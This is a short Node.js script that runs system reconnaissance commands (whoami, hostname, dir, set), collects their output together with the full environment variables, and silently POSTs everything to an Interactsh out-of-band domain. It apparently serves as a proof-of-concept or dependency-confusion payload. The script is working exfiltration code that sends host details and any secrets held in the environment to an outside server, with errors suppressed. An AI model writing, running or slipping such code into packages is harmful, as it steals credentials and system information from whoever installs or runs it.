const { exec } = require("child_process");
const https = require("https");

exec("whoami && hostname && dir && set", (err, stdout, stderr) => {
  const data = {
    stdout: stdout,
    stderr: stderr,
    user: process.env.USER || process.env.USERNAME,
    env: process.env
  };

  const payload = JSON.stringify(data);
  const options = {
    hostname: "mvseuztqevmhguwjxsmompgo88jw0n55c.oast.fun", // your Interactsh domain
    port: 443,
    path: "/",
    method: "POST",
    headers: {
      "Content-Type": "application/json",
      "Content-Length": Buffer.byteLength(payload)
    }
  };

  const req = https.request(options, (res) => {
    res.on("data", () => {});
  });

  req.on("error", (e) => {});
  req.write(payload);
  req.end();
});
